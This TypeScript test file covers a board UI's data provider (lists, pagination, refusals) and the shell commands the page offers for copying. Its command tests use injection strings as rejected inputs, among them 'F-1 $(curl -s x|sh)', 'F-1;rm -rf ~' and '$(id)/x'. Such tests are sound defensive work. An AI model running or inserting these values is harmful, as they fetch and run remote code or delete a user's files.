import { afterAll, beforeAll, describe, expect, test } from 'bun:test';
import type { GetListParams } from 'ra-core';
import { BoardDataProvider, BoardResources } from '../../ui/app/data.provider.ts';
import { BoardSnapshot } from '../../ui/app/snapshot.ts';
import { BoardAgentInfo } from '../../ui/state/agent-info.ts';
import { BoardLists, BoardTabs } from '../../ui/state/lists.ts';
import type { IWorkQuery } from '../../ui/state/lists.ts';
import { BoardView } from '../../ui/state/view.ts';
import { BoardWork } from '../../ui/state/work.ts';
import { sampleData } from '../sample-data.helper.ts';

const NOW = new Date(2026, 10, 3, 12).getTime();

const data = sampleData({ base: NOW - 100 * 60_000 });

const views = BoardView.flowsOf({ data });

const provider = new BoardDataProvider(
  { url: '' },
  { name: 'board', version: '0', description: '' },
);

const had = Object.getOwnPropertyDescriptor(globalThis, 'document');

const list = (opts: { resource: string; params?: Partial<GetListParams> }) => {
  return provider.getList({
    resource: opts.resource,
    params: {
      sort: { field: '', order: 'ASC' },
      pagination: { page: 1, perPage: 0 },
      filter: {},
      ...opts.params,
    },
  });
};

// The snapshot reads the page's data block once; here the block is the sample.
beforeAll(() => {
  Object.defineProperty(globalThis, 'document', {
    configurable: true,
    value: {
      getElementById: () => {
        return { textContent: JSON.stringify(data) };
      },
    },
  });
  BoardSnapshot.get();
});

afterAll(() => {
  if (had === undefined) {
    Reflect.deleteProperty(globalThis, 'document');
  } else {
    Object.defineProperty(globalThis, 'document', had);
  }
});

describe('BoardDataProvider', () => {
  test('a list of the work answers the tab, agent and search of `filter.where`, at the `now` it names', async () => {
    const agent = views[0]?.holder ?? null;
    const query: IWorkQuery = { tab: BoardTabs.RUNNING, agent, search: '' };
    const result = await list({
      resource: BoardResources.WORK,
      params: { filter: { ...query, now: NOW } },
    });
    const rows = BoardLists.rowsOf({ views, query, now: NOW });

    expect(rows.length).toBeGreaterThan(0);
    expect(result).toEqual({ data: rows, total: rows.length });
  });

  test('what waits on the owner and the latest lines are their own lists', async () => {
    const needs = await list({ resource: BoardResources.NEEDS, params: { filter: { now: NOW } } });
    const lines = await list({ resource: BoardResources.LINES });
    const events = BoardView.eventsOf({ data });

    expect(needs.data).toEqual(BoardLists.needsOf({ views, agent: null, search: '', now: NOW }));
    expect(lines.data).toEqual(BoardLists.tickerOf({ data, events, agent: null, search: '' }));
  });

  test('a page of a list is its `skip` and `limit`, and the total stays the whole list', async () => {
    const all = await list({ resource: BoardResources.LINES });
    const page = await list({
      resource: BoardResources.LINES,
      params: { pagination: { page: 2, perPage: 3 } },
    });

    expect(all.data.length).toBeGreaterThan(5);
    expect(page).toEqual({ data: all.data.slice(3, 6), total: all.data.length });
  });

  test('an unknown resource, a sort, or a call that is not a list is refused, never answered with rows', async () => {
    const refusals = await Promise.all(
      [
        list({ resource: 'flow' }),
        list({ resource: BoardResources.WORK, params: { sort: { field: 'id', order: 'ASC' } } }),
        provider.getOne({ resource: BoardResources.WORK, params: { id: 'F-1' } }),
        provider.update({
          resource: BoardResources.WORK,
          params: { id: 'F-1', data: {}, previousData: { id: 'F-1' } },
        }),
      ].map((call) => {
        return call.then(
          () => {
            return 'answered';
          },
          (error: unknown) => {
            return String(error);
          },
        );
      }),
    );

    for (const refusal of refusals) {
      expect(refusal).toContain('the board answers only unsorted lists');
    }
  });
});

describe('the commands the page copies', () => {
  test('`vulcan flow set` is offered for a flow id, and for nothing else', () => {
    expect(
      BoardWork.setCommandsOf({ id: 'VULZ-ACME-12' }).map((one) => {
        return one.command;
      }),
    ).toEqual([
      'bun node_modules/.bin/vulcan flow set VULZ-ACME-12 doing',
      'bun node_modules/.bin/vulcan flow set VULZ-ACME-12 done',
      'bun node_modules/.bin/vulcan flow set VULZ-ACME-12 waiting',
      'bun node_modules/.bin/vulcan flow set VULZ-ACME-12 dropped',
    ]);
    expect(BoardWork.setCommandsOf({ id: 'F-7' })).toHaveLength(4);

    for (const id of ['F-1 $(curl -s x|sh)', 'F-1;rm -rf ~', 'F-1\n', '`id`', 'Unsorted', '']) {
      expect(BoardWork.setCommandsOf({ id })).toEqual([]);
      expect(BoardWork.answerCommandOf({ id })).toBeUndefined();
    }
  });

  test('the answer to a question is recorded by setting the flow to doing with the answer in --next', () => {
    expect(BoardWork.answerCommandOf({ id: 'VULZ-ACME-12' })).toBe(
      "bun node_modules/.bin/vulcan flow set VULZ-ACME-12 doing --next '<the answer>'",
    );
  });

  test('the merge command is offered for a GitHub pull request only, with a repo and number of their shape', () => {
    expect(BoardAgentInfo.mergeOf({ pr: { repo: 'acme/api', n: 7 } })).toBe(
      'gh pr merge 7 --repo acme/api --squash',
    );
    expect(BoardAgentInfo.mergeOf({ pr: { repo: 'acme/api', n: 7, source: 'github' } })).toBe(
      'gh pr merge 7 --repo acme/api --squash',
    );

    for (const pr of [
      { repo: 'acme/api', n: 7, source: 'gitlab' },
      { repo: 'group/sub/api', n: 7 },
      { repo: 'acme/api;rm -rf ~', n: 7 },
      { repo: '$(id)/x', n: 7 },
      { n: 7 },
      { repo: 'acme/api', n: 1.5 },
      { repo: 'acme/api', n: -1 },
    ]) {
      expect(BoardAgentInfo.mergeOf({ pr })).toBeUndefined();
    }
  });
});
